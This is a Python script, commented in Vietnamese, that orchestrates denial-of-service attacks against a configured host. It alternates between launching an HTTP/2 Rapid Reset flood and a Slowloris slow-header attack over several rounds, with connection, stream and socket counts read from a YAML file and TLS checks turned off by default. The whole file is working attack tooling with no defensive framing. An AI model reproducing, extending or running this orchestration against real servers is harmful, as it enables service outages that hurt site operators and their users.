import argparse
import asyncio
import subprocess
import yaml
import sys


def load_config(path):
    with open(path, "r") as f:
        return yaml.safe_load(f)


async def run_vector(name, cfg):
    target = cfg["target"]
    if name == "rapid_reset":
        rc = cfg["rapid_reset"]
        cmd = [
            sys.executable, "rapid_reset.py",
            "--host", target["host"],
            "--port", str(target["port"]),
            "--scheme", target.get("scheme", "https"),
            "--connections", str(rc["connections"]),
            "--streams", str(rc["streams_per_conn"]),
            "--duration", str(rc["duration"]),
        ]
        if rc.get("insecure", True):
            cmd.append("--insecure")
    elif name == "slowloris":
        sl = cfg["slowloris"]
        cmd = [
            sys.executable, "slowloris.py",
            "--host", target["host"],
            "--port", str(target["port"]),
            "--sockets", str(sl["sockets"]),
            "--interval", str(sl["header_interval"]),
            "--duration", str(sl["duration"]),
        ]
    else:
        return

    proc = await asyncio.create_subprocess_exec(*cmd)
    await proc.wait()


async def main(args):
    cfg = load_config(args.config)
    cycle = cfg["orchestrator"]["cycle_seconds"]
    vectors = cfg["orchestrator"]["vectors"]

    print(f"Orchestrator: cycle={cycle}s, vectors={vectors}")
    # Chạy tuần tự luân phiên: mỗi vector chạy hết cycle rồi chuyển
    for _ in range(args.rounds):
        for v in vectors:
            print(f"[+] Running vector: {v}")
            # Tạm override duration = cycle
            cfg[v]["duration"] = cycle
            await run_vector(v, cfg)


def parse_args():
    p = argparse.ArgumentParser()
    p.add_argument("--config", default="config.yaml")
    p.add_argument("--rounds", type=int, default=3)
    return p.parse_args()


if __name__ == "__main__":
    asyncio.run(main(parse_args()))